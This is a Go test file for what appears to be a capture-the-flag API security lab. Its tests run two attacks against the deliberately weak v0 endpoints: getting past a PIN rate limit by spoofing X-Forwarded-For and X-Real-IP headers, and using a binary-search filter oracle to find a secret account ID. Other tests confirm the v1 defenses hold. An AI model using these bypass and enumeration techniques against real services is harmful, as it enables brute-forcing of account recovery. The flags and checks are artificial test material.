package apireconrange_test

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"apireconrange"
)

func newTestServer() (*apireconrange.Store, *httptest.Server) {
	store := apireconrange.NewStore()
	srv := httptest.NewServer(store.Routes())
	return store, srv
}

func TestCatalogAndReset(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	resp, err := http.Get(srv.URL + "/labs")
	if err != nil {
		t.Fatalf("failed to GET /labs: %v", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 OK from /labs, got %d", resp.StatusCode)
	}

	var labs []apireconrange.LabInfo
	if err := json.NewDecoder(resp.Body).Decode(&labs); err != nil {
		t.Fatalf("failed to decode catalog JSON: %v", err)
	}

	if len(labs) < 2 {
		t.Fatalf("expected at least 2 labs in catalog, got %d", len(labs))
	}

	resetResp, err := http.Post(srv.URL+"/reset", "application/json", nil)
	if err != nil {
		t.Fatalf("failed to POST /reset: %v", err)
	}
	defer resetResp.Body.Close()

	if resetResp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 OK from /reset, got %d", resetResp.StatusCode)
	}
	t.Log("✓ Catalog and /reset endpoints verified")
}

func TestV0RateLimitLockoutSingleIP(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	targetIP := "198.51.100.22"

	// Send 5 incorrect attempts from the same IP
	for i := 1; i <= 5; i++ {
		body, _ := json.Marshal(map[string]string{"pin": fmt.Sprintf("%03d", i)})
		req, _ := http.NewRequest(http.MethodPost, srv.URL+"/v0/api/recover/verify", bytes.NewReader(body))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Forwarded-For", targetIP)

		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("request %d failed: %v", i, err)
		}
		resp.Body.Close()

		if resp.StatusCode != http.StatusBadRequest {
			t.Fatalf("attempt %d: expected 400 Bad Request for incorrect PIN, got %d", i, resp.StatusCode)
		}
	}

	// 6th attempt from the same IP must be rate-limited (HTTP 429)
	body, _ := json.Marshal(map[string]string{"pin": "000"})
	req, _ := http.NewRequest(http.MethodPost, srv.URL+"/v0/api/recover/verify", bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Forwarded-For", targetIP)

	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("6th request failed: %v", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusTooManyRequests {
		t.Fatalf("expected 429 Too Many Requests on 6th attempt, got %d", resp.StatusCode)
	}
	t.Log("✓ Verified v0 properly triggers 429 after 5 failed attempts from a single IP")
}

func TestV0RateLimitBypassHeaderSpoofing(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	// 1. Lock out IP 10.0.0.1 with 5 failed attempts
	for i := 1; i <= 5; i++ {
		body, _ := json.Marshal(map[string]string{"pin": "001"})
		req, _ := http.NewRequest(http.MethodPost, srv.URL+"/v0/api/recover/verify", bytes.NewReader(body))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Forwarded-For", "10.0.0.1")

		resp, _ := http.DefaultClient.Do(req)
		resp.Body.Close()
	}

	// Verify 10.0.0.1 is locked out
	lockedBody, _ := json.Marshal(map[string]string{"pin": apireconrange.SecretPIN})
	lockedReq, _ := http.NewRequest(http.MethodPost, srv.URL+"/v0/api/recover/verify", bytes.NewReader(lockedBody))
	lockedReq.Header.Set("Content-Type", "application/json")
	lockedReq.Header.Set("X-Forwarded-For", "10.0.0.1")

	lockedResp, err := http.DefaultClient.Do(lockedReq)
	if err != nil {
		t.Fatal(err)
	}
	defer lockedResp.Body.Close()

	if lockedResp.StatusCode != http.StatusTooManyRequests {
		t.Fatalf("expected 429 on 10.0.0.1, got %d", lockedResp.StatusCode)
	}

	// 2. Rotate X-Forwarded-For to a new IP (10.0.0.2) to bypass rate limiting
	bypassBody, _ := json.Marshal(map[string]string{"pin": apireconrange.SecretPIN})
	bypassReq, _ := http.NewRequest(http.MethodPost, srv.URL+"/v0/api/recover/verify", bytes.NewReader(bypassBody))
	bypassReq.Header.Set("Content-Type", "application/json")
	bypassReq.Header.Set("X-Forwarded-For", "10.0.0.2")

	bypassResp, err := http.DefaultClient.Do(bypassReq)
	if err != nil {
		t.Fatal(err)
	}
	defer bypassResp.Body.Close()

	if bypassResp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 OK after rotating X-Forwarded-For, got %d", bypassResp.StatusCode)
	}

	var res map[string]any
	json.NewDecoder(bypassResp.Body).Decode(&res)
	flag, _ := res["flag"].(string)
	if flag != apireconrange.FlagRateLimit {
		t.Fatalf("expected flag %s, got %v", apireconrange.FlagRateLimit, res)
	}
	t.Logf("✓ Vulnerability confirmed: v0 rate limit bypassed via X-Forwarded-For rotation, leaked: %s", flag)
}

func TestV0RateLimitBypassXRealIP(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	// Submit correct PIN using rotated X-Real-IP
	body, _ := json.Marshal(map[string]string{"pin": apireconrange.SecretPIN})
	req, _ := http.NewRequest(http.MethodPost, srv.URL+"/v0/api/recover/verify", bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Real-IP", "172.16.50.12")

	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 OK with X-Real-IP, got %d", resp.StatusCode)
	}

	var res map[string]any
	json.NewDecoder(resp.Body).Decode(&res)
	if res["flag"] != apireconrange.FlagRateLimit {
		t.Fatalf("expected flag %s, got %v", apireconrange.FlagRateLimit, res)
	}
	t.Log("✓ Vulnerability confirmed: v0 accepts X-Real-IP for client identification")
}

func TestV1RateLimitIgnoresHeaders(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	// In v1, send 5 failed attempts with differing X-Forwarded-For headers
	for i := 1; i <= 5; i++ {
		body, _ := json.Marshal(map[string]string{"pin": fmt.Sprintf("%03d", i)})
		req, _ := http.NewRequest(http.MethodPost, srv.URL+"/v1/api/recover/verify", bytes.NewReader(body))
		req.Header.Set("Content-Type", "application/json")
		// Attacker attempts to spoof a different IP per request
		req.Header.Set("X-Forwarded-For", fmt.Sprintf("192.0.2.%d", i))

		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("request %d failed: %v", i, err)
		}
		resp.Body.Close()

		if resp.StatusCode != http.StatusBadRequest {
			t.Fatalf("attempt %d: expected 400 Bad Request, got %d", i, resp.StatusCode)
		}
	}

	// 6th attempt with yet another spoofed IP MUST BE BLOCKED with 429
	// because v1 strictly keys on RemoteAddr and ignores client headers
	body, _ := json.Marshal(map[string]string{"pin": apireconrange.SecretPIN})
	req, _ := http.NewRequest(http.MethodPost, srv.URL+"/v1/api/recover/verify", bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Forwarded-For", "192.0.2.99")

	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusTooManyRequests {
		t.Fatalf("expected 429 Too Many Requests on v1 despite header spoofing, got %d", resp.StatusCode)
	}
	t.Log("✓ Defense verified: v1 ignores spoofed headers and correctly locks out client based on RemoteAddr")
}

func TestV1IPv6SubnetMasking(t *testing.T) {
	// Verify IPv4 returns exact IP
	r1, _ := http.NewRequest("GET", "/", nil)
	r1.RemoteAddr = "203.0.113.195:43210"
	ip1 := apireconrange.ExtractV1ClientIP(r1)
	if ip1 != "203.0.113.195" {
		t.Fatalf("expected IPv4 address, got %q", ip1)
	}

	// Verify IPv6 addresses in same /64 subnet aggregate to the same bucket key
	r2, _ := http.NewRequest("GET", "/", nil)
	r2.RemoteAddr = "[2001:db8:abcd:0012:0000:0000:0000:0001]:12345"
	ip2 := apireconrange.ExtractV1ClientIP(r2)

	r3, _ := http.NewRequest("GET", "/", nil)
	r3.RemoteAddr = "[2001:db8:abcd:0012:ffff:eeee:dddd:cccc]:54321"
	ip3 := apireconrange.ExtractV1ClientIP(r3)

	if ip2 != ip3 {
		t.Fatalf("expected IPv6 /64 aggregation to match: %q != %q", ip2, ip3)
	}
	if !strings.HasSuffix(ip2, "/64") {
		t.Fatalf("expected /64 suffix on IPv6 key, got %q", ip2)
	}
	t.Logf("✓ IPv6 /64 subnet aggregation verified: %s matches %s -> %s", r2.RemoteAddr, r3.RemoteAddr, ip2)
}

func TestV0BinarySearchFilterOracle(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	// 1. Test binary search oracle over the 4-digit identifier space (0000..9999)
	low := 0
	high := 9999
	steps := 0

	for low <= high {
		steps++
		mid := (low + high) / 2
		probe := fmt.Sprintf("usr_sec_%04d", mid)

		resp, err := http.Get(fmt.Sprintf("%s/v0/api/account/filter?id_gt=%s", srv.URL, probe))
		if err != nil {
			t.Fatalf("probe %s failed: %v", probe, err)
		}

		var res struct {
			Matched bool `json:"matched"`
			Count   int  `json:"count"`
		}
		json.NewDecoder(resp.Body).Decode(&res)
		resp.Body.Close()

		if res.Matched {
			// secret ID > probe, so search upper half
			low = mid + 1
		} else {
			// secret ID <= probe, search lower half
			high = mid - 1
		}
	}

	resolvedID := fmt.Sprintf("usr_sec_%04d", low)
	if resolvedID != apireconrange.SecretAdminID {
		t.Fatalf("binary search failed: resolved %s, expected %s", resolvedID, apireconrange.SecretAdminID)
	}
	t.Logf("✓ Binary search oracle successfully converged to %s in %d steps", resolvedID, steps)

	// 2. Fetch the resolved secret account by exact ID
	resp, err := http.Get(fmt.Sprintf("%s/v0/api/account/filter?id=%s", srv.URL, resolvedID))
	if err != nil {
		t.Fatalf("failed to fetch resolved account: %v", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 OK for resolved ID, got %d", resp.StatusCode)
	}

	var accRes struct {
		Matched bool                       `json:"matched"`
		Account apireconrange.AccountRecord `json:"account"`
	}
	json.NewDecoder(resp.Body).Decode(&accRes)

	if accRes.Account.SecretKey != apireconrange.FlagOracle {
		t.Fatalf("expected flag %s, got: %+v", apireconrange.FlagOracle, accRes.Account)
	}
	t.Logf("✓ Vulnerability confirmed: secret account flag extracted: %s", accRes.Account.SecretKey)
}

func TestV1RejectsRangeOperatorsOnIdentity(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	// Test inequality operator ?id_gt=... rejected with 400 Bad Request
	resp, err := http.Get(srv.URL + "/v1/api/account/filter?id_gt=usr_sec_5000")
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 Bad Request on v1 id_gt query, got %d", resp.StatusCode)
	}

	body, _ := io.ReadAll(resp.Body)
	if !strings.Contains(string(body), "range operators disallowed on identity fields") {
		t.Fatalf("expected error message 'range operators disallowed on identity fields', got: %s", string(body))
	}

	// Test exact ID lookup is still permitted
	exactResp, err := http.Get(srv.URL + "/v1/api/account/filter?id=" + apireconrange.SecretAdminID)
	if err != nil {
		t.Fatal(err)
	}
	defer exactResp.Body.Close()

	if exactResp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 OK for exact identity lookup on v1, got %d", exactResp.StatusCode)
	}
	t.Log("✓ Defense verified: v1 rejects inequality operators on identity fields while preserving exact lookups")
}

func TestVerifyEndpoint(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	// Verify FlagRateLimit
	rlResp, err := http.Get(srv.URL + "/verify?flag=" + apireconrange.FlagRateLimit)
	if err != nil {
		t.Fatal(err)
	}
	defer rlResp.Body.Close()

	var rlRes map[string]any
	json.NewDecoder(rlResp.Body).Decode(&rlRes)
	if rlRes["solved"] != true || rlRes["lab"] != "ratelimit" {
		t.Fatalf("expected FlagRateLimit to verify solved=true, got %v", rlRes)
	}

	// Verify FlagOracle
	oracleResp, err := http.Get(srv.URL + "/verify?flag=" + apireconrange.FlagOracle)
	if err != nil {
		t.Fatal(err)
	}
	defer oracleResp.Body.Close()

	var oracleRes map[string]any
	json.NewDecoder(oracleResp.Body).Decode(&oracleRes)
	if oracleRes["solved"] != true || oracleRes["lab"] != "oracle" {
		t.Fatalf("expected FlagOracle to verify solved=true, got %v", oracleRes)
	}

	// Verify invalid flag
	badResp, err := http.Get(srv.URL + "/verify?flag=FLAG{fake_invalid_flag}")
	if err != nil {
		t.Fatal(err)
	}
	defer badResp.Body.Close()

	if badResp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 Bad Request for fake flag, got %d", badResp.StatusCode)
	}
	t.Log("✓ /verify endpoint verified for both flags")
}
